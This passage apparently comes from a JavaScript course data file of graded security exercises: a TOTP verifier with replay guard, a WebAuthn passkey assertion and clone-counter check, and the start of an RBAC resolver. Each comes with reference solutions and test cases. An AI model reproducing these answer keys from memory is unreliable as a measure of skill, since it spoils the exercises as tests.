    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Raw(keyBytes, msgBytes) {
  let k = keyBytes.slice();
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(msgBytes));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner));
}

/**
 * @param {string} secretAscii
 * @param {string} userCode
 * @param {number} nowSec
 * @param {{ periodSec?: number, windowSteps?: number, lastUsedStep?: number }} [config]
 */
function verifyTotpCode(secretAscii, userCode, nowSec, config = {}) {
  // Implement RFC 6238 HMAC-SHA256 TOTP verifier with replay guard
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Raw(keyBytes, msgBytes) {
  let k = keyBytes.slice();
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(msgBytes));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner));
}

function verifyTotpCode(secretAscii, userCode, nowSec, config = {}) {
  if (typeof userCode !== 'string' || !/^\\d{6}$/.test(userCode)) {
    return { verified: false, reason: 'INVALID_CODE_FORMAT', matchedStep: null };
  }
  const periodSec = config.periodSec || 30;
  const windowSteps = config.windowSteps !== undefined ? config.windowSteps : 1;
  const lastUsedStep = config.lastUsedStep !== undefined ? config.lastUsedStep : -1;
  const keyBytes = _utf8Bytes(secretAscii);
  const curStep = Math.floor(nowSec / periodSec);

  for (let step = curStep - windowSteps; step <= curStep + windowSteps; step++) {
    const cBytes = new Array(8).fill(0);
    let tmp = step;
    for (let i = 7; i >= 0; i--) {
      cBytes[i] = tmp & 0xff;
      tmp = Math.floor(tmp / 256);
    }
    const digest = _hmacSha256Raw(keyBytes, cBytes);
    const offset = digest[digest.length - 1] & 0x0f;
    const binCode =
      ((digest[offset] & 0x7f) << 24) |
      ((digest[offset + 1] & 0xff) << 16) |
      ((digest[offset + 2] & 0xff) << 8) |
      (digest[offset + 3] & 0xff);
    const candidate = String(binCode % 1000000).padStart(6, '0');

    let diff = 0;
    for (let i = 0; i < 6; i++) diff |= candidate.charCodeAt(i) ^ userCode.charCodeAt(i);
    if (diff === 0) {
      if (step <= lastUsedStep) {
        return { verified: false, reason: 'TOTP_STEP_REPLAYED', matchedStep: step };
      }
      return { verified: true, reason: 'OK', matchedStep: step };
    }
  }
  return { verified: false, reason: 'INVALID_TOTP_CODE', matchedStep: null };
}`,
      hints: [
        'Write <code>step</code> into an 8-byte big-endian array using <code>Math.floor(tmp / 256)</code> (not 32-bit bitshifts!).',
        'Check all steps in <code>[curStep - windowSteps, curStep + windowSteps]</code> and guard matched steps against <code>lastUsedStep</code>.'
      ],
      tests: [
        {
          description: 'Accepts drifted TOTP code from previous 30s step within window=1',
          input: ['NEXUS-SECRET-2026', '756796', 1700000010, { periodSec: 30, windowSteps: 1, lastUsedStep: -1 }],
          expected: { verified: true, reason: 'OK', matchedStep: 56666666 }
        },
        {
          description: 'Blocks same-step TOTP replay when matchedStep <= lastUsedStep',
          input: ['NEXUS-SECRET-2026', '223132', 1700000010, { periodSec: 30, windowSteps: 1, lastUsedStep: 56666667 }],
          expected: { verified: false, reason: 'TOTP_STEP_REPLAYED', matchedStep: 56666667 }
        },
        {
          description: 'Rejects stale TOTP code from 3 steps ago outside window=1',
          input: ['NEXUS-SECRET-2026', '992907', 1700000010, { periodSec: 30, windowSteps: 1, lastUsedStep: -1 }],
          expected: { verified: false, reason: 'INVALID_TOTP_CODE', matchedStep: null }
        }
      ]
    },
    {
      id: 'sec-25',
      title: 'WebAuthn / FIDO2 Passkey Assertion & Clone Counter Guard',
      tier: 'Tier 3: OAuth 2.0, OIDC, PKCE & Identity Federation',
      difficulty: 'Expert',
      xp: 200,
      conceptExplanation: `<h4>Why Passkeys / FIDO2 Are Phishing-Proof (Even on Exact Lookalike Domains)</h4>
<p>TOTP codes and SMS OTPs are phishable: an AiTM reverse-proxy at <code>nexustrad3.com</code> forwards your 6-digit code in real time. <strong>WebAuthn (FIDO2)</strong> binds authentication cryptographically inside hardware/OS authenticators using the browser-verified TLS <strong>Origin</strong>:</p>
<ul>
  <li><strong>Origin Binding:</strong> The authenticator signs <code>clientDataJSON</code> containing the true browser origin (<code>https://app.nexustrade.io</code>). A proxy at <code>https://evil.com</code> fails verification automatically!</li>
  <li><strong>User Presence (UP, bit <code>0x01</code>) &amp; User Verification (UV, bit <code>0x04</code>):</strong> Bitmask flags confirm tactile press + biometric/PIN check on hardware.</li>
  <li><strong>Monotonic <code>signCount</code> Clone Detection:</strong> Hardware keys increment a counter on each signature. If a non-zero counter fails to increase strictly (<code>incoming &lt;= stored</code>), the key may have been cloned!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Hardware Security Key & Passkey Step-Up Before Treasury Transfers',
        explanation: 'Use FIDO2 WebAuthn via OIDC/IdP step-up rather than SMS/TOTP alone for NexusTrade institutional admins to achieve phishing-resistant AAL3 assurance.'
      },
      interviewQuestion: {
        targetFirms: 'Apple, Yubico, Google, Cloudflare',
        question: 'Explain why FIDO2/WebAuthn stops reverse-proxy phishing (AiTM) where TOTP fails, and what signCount regression indicates.',
        whatInterviewerExpects: 'The browser (not page JS) embeds the real TLS origin inside signed clientDataJSON so lookalike proxy domains cannot produce a valid signature for the legitimate RP origin. signCount failing to exceed stored non-zero count alerts the RP of a duplicated/cloned hardware authenticator.',
        trapToAvoid: 'Rejecting signCount === 0 on cloud-synced passkeys when stored signCount is also 0 (per W3C WebAuthn spec, 0->0 is valid for counterless passkeys!).',
        modelAnswer: '<p>In WebAuthn, the browser passes the true page origin directly into the hardware-signed <code>clientData</code>; an AiTM phishing proxy on an impostor domain fails origin matching cleanly. During assertion checks, enforce <code>type === "webauthn.get"</code>, exact origin + challenge, UP/UV flags, and if either stored or incoming <code>signCount &gt; 0</code>, require strict monotonic increase (<code>incoming &gt; stored</code>) to catch cloned keys.</p>'
      },
      beginnerGuide: [
        "<h4>Why WebAuthn / FIDO2 Passkeys Exist</h4>",
        "<p>Even 6-digit TOTP apps have one fatal flaw: an attacker running a reverse-proxy phishing site (like <code>nexustrad3.com</code>) simply asks you for your username, password, and 6-digit TOTP code, forwards all three to the real <code>nexustrade.io</code> in real time, and steals your authenticated session! <strong>WebAuthn / FIDO2 Passkeys</strong> make phishing mathematically impossible.</p>",
        "<h4>How Passkeys Defeat Lookalike Phishing Sites</h4>",
        "<p>With WebAuthn, your browser (NOT the webpage JavaScript!) reads the real domain in the address bar and tells your hardware key or FaceID chip to sign a challenge bound specifically to that exact origin. If you are on <code>nexustrad3.com</code>, your passkey won't even unlock the key for <code>nexustrade.io</code>—and even if tricked, the signed <code>clientData.origin</code> won't match!</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Verify <code>type</code> and single-use <code>challenge</code>:</strong> Ensure <code>clientData.type === \"webauthn.get\"</code> and matches the random challenge your server issued.</li>",
        "  <li><strong>Verify exact RP <code>origin</code> &amp; <code>rpIdHash</code>:</strong> Ensure <code>clientData.origin === expectedOrigin</code> (e.g., <code>https://app.nexustrade.io</code>) and authenticator data's <code>rpIdHash</code> matches <code>SHA256(rpId)</code>.</li>",
        "  <li><strong>Check User Presence (UP) &amp; User Verification (UV) flags:</strong> Confirm a human actually tapped/authenticated via PIN or biometric when required by policy.</li>",
        "  <li><strong>Check Clone Counter (<code>signCount</code>):</strong> If either stored or incoming <code>signCount &gt; 0</code>, require <code>incoming &gt; stored</code> to catch cloned hardware tokens (while allowing <code>0 -&gt; 0</code> for counterless synced cloud passkeys!).</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix apps achieve FIDO2/Passkey assurance (NIST AAL3) by delegating authentication via OIDC/SAML to Okta/Entra ID with phishing-resistant Conditional Access policies requiring FIDO2/Windows Hello/TouchID before issuing the session.",
        inFullStack: "Full-stack apps integrate <code>@simplewebauthn/server</code> directly in the Auth BFF to store public keys per user, validate <code>clientDataJSON</code> + <code>authenticatorData</code> flags + COSE/ECDSA signatures, and track monotonic <code>signCount</code>.",
        mentalBridge: "Passwords and TOTP ask the user to read and type a shared secret (which phishing proxies steal); WebAuthn lets the browser cryptographically verify the TLS origin inside a hardware asymmetric signature."
      },
      realtimeExample: {
        title: "NexusTrade Institutional Passkey Step-Up Verifier",
        scenario: "Before releasing a $1M+ treasury payout, NexusTrade requires a FIDO2 passkey assertion with <code>userVerified: true</code> and monotonic clone-counter checks.",
        code: [
          "import { verifyAuthenticationResponse } from '@simplewebauthn/server';",
          "",
          "export async function verifyTreasuryPasskeyStepUp(assertionBody, expectedChallenge, credRow) {",
          "  const verification = await verifyAuthenticationResponse({",
          "    response: assertionBody,",
          "    expectedChallenge,",
          "    expectedOrigin: 'https://app.nexustrade.io',",
          "    expectedRPID: 'app.nexustrade.io',",
          "    requireUserVerification: true,",
          "    credential: {",
          "      id: credRow.credentialId,",
          "      publicKey: credRow.publicKeyBytes,",
          "      counter: credRow.signCount",
          "    }",
          "  });",
          "  if (!verification.verified) throw new Error('PASSKEY_VERIFICATION_FAILED');",
          "  const nextCount = verification.authenticationInfo.newCounter;",
          "  if ((credRow.signCount > 0 || nextCount > 0) && nextCount <= credRow.signCount) {",
          "    throw new Error('POSSIBLE_CLONED_AUTHENTICATOR');",
          "  }",
          "  return nextCount;",
          "}"
        ].join('\n'),
        walkthrough: "Setting <code>requireUserVerification: true</code> enforces biometric/PIN confirmation (UV bit), binding to <code>expectedOrigin</code> blocks AiTM reverse proxies, and checking <code>nextCount &gt; credRow.signCount</code> when counters are active flags physical key cloning immediately."
      },
      interviewQuestions: [
        {
          targetFirms: "Apple, Yubico, Google, Cloudflare",
          question: "Explain why FIDO2/WebAuthn stops reverse-proxy phishing (AiTM) where TOTP fails, and what signCount regression indicates.",
          whatInterviewerExpects: "The browser (not page JS) embeds the real TLS origin inside signed clientDataJSON so lookalike proxy domains cannot produce a valid signature for the legitimate RP origin. signCount failing to exceed stored non-zero count alerts the RP of a duplicated/cloned hardware authenticator.",
          trapToAvoid: "Rejecting signCount === 0 on cloud-synced passkeys when stored signCount is also 0 (per W3C WebAuthn spec, 0->0 is valid for counterless passkeys!).",
          modelAnswer: "<p>In WebAuthn, the browser passes the true page origin directly into the hardware-signed <code>clientData</code>; an AiTM phishing proxy on an impostor domain fails origin matching cleanly. During assertion checks, enforce <code>type === \"webauthn.get\"</code>, exact origin + challenge, UP/UV flags, and if either stored or incoming <code>signCount &gt; 0</code>, require strict monotonic increase (<code>incoming &gt; stored</code>) to catch cloned keys.</p>"
        },
        {
          targetFirms: "Apple, Yubico, Google",
          question: "Why do modern cloud-synced passkeys (iCloud Keychain / Google Password Manager) report <code>signCount = 0</code> on every login, and why must you NOT flag that as a cloned key?",
          whatInterviewerExpects: "Multi-device synced passkeys cannot maintain a single monotonic hardware counter across 4 phones/laptops offline, so W3C WebAuthn Level 2/3 explicitly permits constant <code>0</code> counters; cloning detection applies only when <code>stored &gt; 0</code> or <code>incoming &gt; 0</code>.",
          trapToAvoid: "Enforcing <code>incomingSignCount &gt; storedSignCount</code> unconditionally (locks out all Apple/Google Passkey users on their 2nd login!).",
          modelAnswer: "<p>Synced passkeys execute simultaneously on a user's Mac, iPhone, and iPad without a shared global counter, so the W3C WebAuthn spec allows <code>signCount === 0</code> indefinitely. Only treat non-advancing counts as a clone alert when either the stored or incoming <code>signCount</code> is non-zero.</p>"
        },
        {
          targetFirms: "Cloudflare, Okta",
          question: "What is the difference between WebAuthn <code>UP</code> (User Presence) and <code>UV</code> (User Verification), and when do you need <code>UV</code>?",
          whatInterviewerExpects: "<code>UP</code> only proves someone physically touched the USB key (no PIN/biometric, useful as 2nd factor after password); <code>UV</code> proves local PIN/biometric verification on the device itself (mandatory for passwordless passkeys and AAL3 step-up).",
          trapToAvoid: "Accepting <code>UP</code> alone for passwordless single-step passkey login (any thief who picks up an unlocked YubiKey could tap it!).",
          modelAnswer: "<p><code>UP</code> (User Presence) merely confirms a finger touched a capacitive sensor—anyone holding a stolen YubiKey passes <code>UP</code>. <code>UV</code> (User Verification) proves the device verified the owner via FaceID, TouchID, or hardware PIN—which is mandatory for passwordless passkey logins and high-value step-ups.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>verifyWebAuthnAssertion(assertion, credentialRecord, policy)</code>.</p>
<ul>
  <li><code>assertion</code>: <code>{ type, challenge, origin, flags, signCount, signatureValid }</code></li>
  <li><code>credentialRecord</code>: <code>{ credentialId, signCount }</code></li>
  <li><code>policy</code>: <code>{ expectedChallenge, expectedOrigin, requireUserVerification }</code></li>
  <li>Validate in exact order:
    <ol>
      <li><code>assertion.type === 'webauthn.get'</code> (else <code>'INVALID_CEREMONY_TYPE'</code>).</li>
      <li>Constant-time match <code>assertion.challenge === policy.expectedChallenge</code> (else <code>'CHALLENGE_MISMATCH'</code>).</li>
      <li><code>assertion.origin === policy.expectedOrigin</code> (else <code>'PHISHING_ORIGIN_MISMATCH'</code>).</li>
      <li><code>(assertion.flags &amp; 0x01) !== 0</code> (UP bit, else <code>'USER_NOT_PRESENT'</code>).</li>
      <li>If <code>policy.requireUserVerification</code>, require <code>(assertion.flags &amp; 0x04) !== 0</code> (UV bit, else <code>'USER_VERIFICATION_REQUIRED'</code>).</li>
      <li><code>assertion.signatureValid === true</code> (else <code>'INVALID_ASSERTION_SIGNATURE'</code>).</li>
      <li>Clone check: if <code>(credentialRecord.signCount &gt; 0 || assertion.signCount &gt; 0) &amp;&amp; assertion.signCount &lt;= credentialRecord.signCount</code> → return <code>{ verified: false, reason: 'CLONED_AUTHENTICATOR_DETECTED', nextSignCount: credentialRecord.signCount }</code>.</li>
    </ol>
  </li>
  <li>On success return <code>{ verified: true, reason: 'OK', nextSignCount: assertion.signCount }</code>.</li>
</ul>`,
      functionName: 'verifyWebAuthnAssertion',
      starterCode: `/**
 * @param {Object} assertion
 * @param {Object} credentialRecord
 * @param {Object} policy
 */
function verifyWebAuthnAssertion(assertion, credentialRecord, policy) {
  // Implement W3C WebAuthn assertion verifier + clone counter check
}`,
      referenceSolution: `function verifyWebAuthnAssertion(assertion, credentialRecord, policy) {
  if (!assertion || assertion.type !== 'webauthn.get') {
    return { verified: false, reason: 'INVALID_CEREMONY_TYPE', nextSignCount: credentialRecord.signCount };
  }
  const aCh = assertion.challenge || '', eCh = policy.expectedChallenge || '';
  let diff = aCh.length ^ eCh.length;
  const maxL = Math.max(aCh.length, eCh.length);
  for (let i = 0; i < maxL; i++) {
    const ca = aCh.length > 0 ? aCh.charCodeAt(i % aCh.length) : 0;
    const cb = eCh.length > 0 ? eCh.charCodeAt(i % eCh.length) : 0;
    diff |= ca ^ cb;
  }
  if (diff !== 0) {
    return { verified: false, reason: 'CHALLENGE_MISMATCH', nextSignCount: credentialRecord.signCount };
  }
  if (assertion.origin !== policy.expectedOrigin) {
    return { verified: false, reason: 'PHISHING_ORIGIN_MISMATCH', nextSignCount: credentialRecord.signCount };
  }
  if ((assertion.flags & 0x01) === 0) {
    return { verified: false, reason: 'USER_NOT_PRESENT', nextSignCount: credentialRecord.signCount };
  }
  if (policy.requireUserVerification && (assertion.flags & 0x04) === 0) {
    return { verified: false, reason: 'USER_VERIFICATION_REQUIRED', nextSignCount: credentialRecord.signCount };
  }
  if (assertion.signatureValid !== true) {
    return { verified: false, reason: 'INVALID_ASSERTION_SIGNATURE', nextSignCount: credentialRecord.signCount };
  }
  if ((credentialRecord.signCount > 0 || assertion.signCount > 0) && assertion.signCount <= credentialRecord.signCount) {
    return { verified: false, reason: 'CLONED_AUTHENTICATOR_DETECTED', nextSignCount: credentialRecord.signCount };
  }
  return { verified: true, reason: 'OK', nextSignCount: assertion.signCount };
}`,
      hints: [
        'Check bitmask flags <code>0x01</code> (User Present) and <code>0x04</code> (User Verified).',
        'Remember <code>0 -&gt; 0</code> is valid for synced passkeys without hardware counters, while any non-zero counter must increase strictly.'
      ],
      tests: [
        {
          description: 'Approves legitimate WebAuthn passkey assertion with UV flag and incremented counter',
          input: [
            { type: 'webauthn.get', challenge: 'chal-99', origin: 'https://app.nexustrade.io', flags: 0x05, signCount: 42, signatureValid: true },
            { credentialId: 'cred-1', signCount: 41 },
            { expectedChallenge: 'chal-99', expectedOrigin: 'https://app.nexustrade.io', requireUserVerification: true }
          ],
          expected: { verified: true, reason: 'OK', nextSignCount: 42 }
        },
        {
          description: 'Blocks AiTM phishing proxy on impostor origin',
          input: [
            { type: 'webauthn.get', challenge: 'chal-99', origin: 'https://app-nexustrade-io.evil.com', flags: 0x05, signCount: 42, signatureValid: true },
            { credentialId: 'cred-1', signCount: 41 },
            { expectedChallenge: 'chal-99', expectedOrigin: 'https://app.nexustrade.io', requireUserVerification: true }
          ],
          expected: { verified: false, reason: 'PHISHING_ORIGIN_MISMATCH', nextSignCount: 41 }
        },
        {
          description: 'Flags CLONED_AUTHENTICATOR_DETECTED when hardware signCount stalls at 41',
          input: [
            { type: 'webauthn.get', challenge: 'chal-99', origin: 'https://app.nexustrade.io', flags: 0x05, signCount: 41, signatureValid: true },
            { credentialId: 'cred-1', signCount: 41 },
            { expectedChallenge: 'chal-99', expectedOrigin: 'https://app.nexustrade.io', requireUserVerification: true }
          ],
          expected: { verified: false, reason: 'CLONED_AUTHENTICATOR_DETECTED', nextSignCount: 41 }
        }
      ]
    },
    {
      id: 'sec-26',
      title: 'Hierarchical RBAC Permission Resolver (DAG + Cycle Guard)',
      tier: 'Tier 4: Enterprise Authorization — RBAC, ABAC & Multi-Tenancy',
      difficulty: 'Intermediate',
      xp: 125,
      conceptExplanation: `<h4>Role Inheritance Hierarchies Without Infinite Loops or Wildcard Bloat</h4>
<p>Flat RBAC lists duplicate permissions everywhere (<code>USER</code>, <code>SENIOR_TRADER</code>, <code>DESK_HEAD</code>, <code>ADMIN</code>). Enterprise authorization models roles as a <strong>Directed Acyclic Graph (DAG)</strong> where <code>DESK_HEAD</code> inherits <code>SENIOR_TRADER</code>, which inherits <code>TRADER</code>.</p>
<p>Two critical production pitfalls: (1) if an admin accidentally saves a circular inheritance (<code>RoleA -&gt; RoleB -&gt; RoleA</code>), naive recursion crashes with <code>RangeError: Maximum call stack size exceeded</code> (DoS!); (2) namespace wildcards like <code>orders:*</code> should match <code>orders:read</code> but NOT <code>ledger:write</code>.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Project Security User Roles Composed of Module Roles',
        explanation: 'Mendix Project Roles compose multiple Module Roles across domain modules (similar to a 1-hop DAG). In Node/TypeScript APIs, BFS traversal with a visited set computes transitive effective permissions safely.'
      },
      interviewQuestion: {
        targetFirms: 'Atlassian, Salesforce, Okta, Datadog',
        question: 'How do you implement hierarchical RBAC cleanly while protecting your auth middleware against misconfigured role cycles?',
        whatInterviewerExpects: 'Iterative BFS/DFS with a visited Set tracking expanded role names so cycles terminate in O(V + E), optionally supporting wildcard prefix checks and caching materialized permissions.',
        trapToAvoid: 'Using unguarded recursive DFS without tracking visited roles.',
        modelAnswer: '<p>Model roles as a directed graph mapping each role to direct permissions and inherited parent roles. Expand a user roles array via BFS/DFS with a <code>visited</code> Set so accidental cycles cannot cause stack overflow or infinite loops, then evaluate direct or wildcard (<code>prefix:*</code>) permission matches.</p>'
      },
      beginnerGuide: [
        "<h4>Why Hierarchical RBAC Exists</h4>",
        "<p>In a small app, you might have just <code>USER</code> and <code>ADMIN</code>. In a real trading platform like NexusTrade, you have <code>VIEWER</code>, <code>JUNIOR_TRADER</code>, <code>SENIOR_TRADER</code>, <code>DESK_HEAD</code>, <code>COMPLIANCE_AUDITOR</code>, and <code>ADMIN</code>. Copying 40 permission strings onto every senior role quickly becomes an unmaintainable nightmare where someone forgets to revoke a permission across 5 roles!</p>",
        "<h4>Real-World Hazards Without Cycle &amp; Traversal Safety</h4>",
        "<p>Instead of copying permissions, enterprise RBAC builds an inheritance graph: <code>DESK_HEAD</code> inherits <code>SENIOR_TRADER</code>, which inherits <code>JUNIOR_TRADER</code>. However, if an admin accidentally configures Role A inheriting Role B and Role B inheriting Role A, naive recursive permission checks crash the entire Node.js API server with <code>Maximum call stack size exceeded</code> (a denial-of-service outage!).</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Model roles as a directed graph:</strong> Each role lists direct <code>permissions</code> (possibly wildcards like <code>orders:*</code>) and parent <code>inherits</code> roles.</li>",
        "  <li><strong>Traverse iteratively with a <code>visited</code> Set:</strong> Push the user's assigned roles into a queue/stack, and skip any role already in <code>visited</code> so cycles terminate cleanly.</li>",
        "  <li><strong>Match exact or wildcard permissions:</strong> Check if any expanded permission equals <code>requiredPermission</code>, equals <code>*</code>, or matches a prefix wildcard like <code>orders:*</code> against <code>orders:cancel</code>.</li>",
        "  <li><strong>Fail closed on missing roles:</strong> Unknown role names grant zero permissions.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Project Security uses a two-level hierarchy: Project User Roles aggregate multiple Module Roles across domain modules (similar to a 1-hop DAG). Mendix Studio Pro prevents circular module role dependencies natively at design time.",
        inFullStack: "Full-stack Node/TypeScript services build an explicit role-inheritance graph evaluated with iterative BFS + <code>visited</code> Set (and optional startup DAG validation), supporting hierarchical wildcards like <code>orders:*</code>.",
        mentalBridge: "Think of Mendix User Roles bundling Module Roles—except in full-stack code, roles can inherit multiple levels deep, so you traverse the graph with a <code>visited</code> set to stay immune to cycles."
      },
      realtimeExample: {
        title: "NexusTrade Cycle-Safe RBAC Middleware & Startup Validator",
        scenario: "NexusTrade expands hierarchical trader roles via BFS with cycle protection on login/policy checks and pre-materializes effective permissions per role version.",
        code: [
          "export function expandEffectivePermissions(userRoles, roleGraph) {",
          "  const visited = new Set();",
          "  const perms = new Set();",
          "  const queue = [...userRoles];",
          "",
          "  while (queue.length > 0) {",
          "    const roleName = queue.shift();",
          "    if (visited.has(roleName)) continue;",
          "    visited.add(roleName);",
          "    const node = roleGraph[roleName];",
          "    if (!node) continue;",
          "    for (const p of node.permissions || []) perms.add(p);",
          "    for (const parent of node.inherits || []) {",
          "      if (!visited.has(parent)) queue.push(parent);",
          "    }",
          "  }",
          "  return perms;",
          "}"
        ].join('\n'),
        walkthrough: "Tracking <code>visited</code> guarantees <code>O(V + E)</code> worst-case termination even if a corrupted config introduces <code>ROLE_A -&gt; ROLE_B -&gt; ROLE_A</code>, while unknown role strings simply resolve to zero added permissions (fail closed)."
      },
      interviewQuestions: [
        {
          targetFirms: "Atlassian, Salesforce, Okta, Datadog",
          question: "How do you implement hierarchical RBAC cleanly while protecting your auth middleware against misconfigured role cycles?",
          whatInterviewerExpects: "Iterative BFS/DFS with a visited Set tracking expanded role names so cycles terminate in O(V + E), optionally supporting wildcard prefix checks and caching materialized permissions.",
          trapToAvoid: "Using unguarded recursive DFS without tracking visited roles.",
          modelAnswer: "<p>Model roles as a directed graph mapping each role to direct permissions and inherited parent roles. Expand a user roles array via BFS/DFS with a <code>visited</code> Set so accidental cycles cannot cause stack overflow or infinite loops, then evaluate direct or wildcard (<code>prefix:*</code>) permission matches.</p>"
        },
        {
          targetFirms: "Atlassian, Salesforce, Okta",
          question: "If a role hierarchy changes in the database (e.g., <code>TRADER</code> loses <code>wire:approve</code>), why is storing flattened permissions inside 15-minute JWTs risky, and how do you fix it?",
          whatInterviewerExpects: "Stale JWT claims keep revoked permissions alive until token expiry; solve via storing only role/group IDs (or policy epoch version) in JWTs and evaluating/invalidating via fast Redis policy cache + epoch bump.",
          trapToAvoid: "Stuffing 200 expanded permission strings inside the JWT payload.",
          modelAnswer: "<p>Embedding expanded permission arrays inside a JWT bloats headers past HTTP limits AND prevents immediate privilege revocation until the JWT expires. Keep JWTs lean (user ID + tenant + policy epoch), and resolve/cache role permissions server-side in memory or Redis invalidated on policy updates.</p>"
        },
        {
          targetFirms: "Datadog, Stripe",
          question: "Why are overly broad wildcards like <code>orders:*</code> dangerous if a developer later adds a sensitive administrative action <code>orders:override_compliance</code>?",
          whatInterviewerExpects: "Wildcard prefixes silently inherit brand-new dangerous actions added in future releases without security review; prefer explicit action scopes or separate sensitive namespaces (<code>admin:orders:override</code>).",
          trapToAvoid: "Granting <code>resource:*</code> casually across standard user roles.",
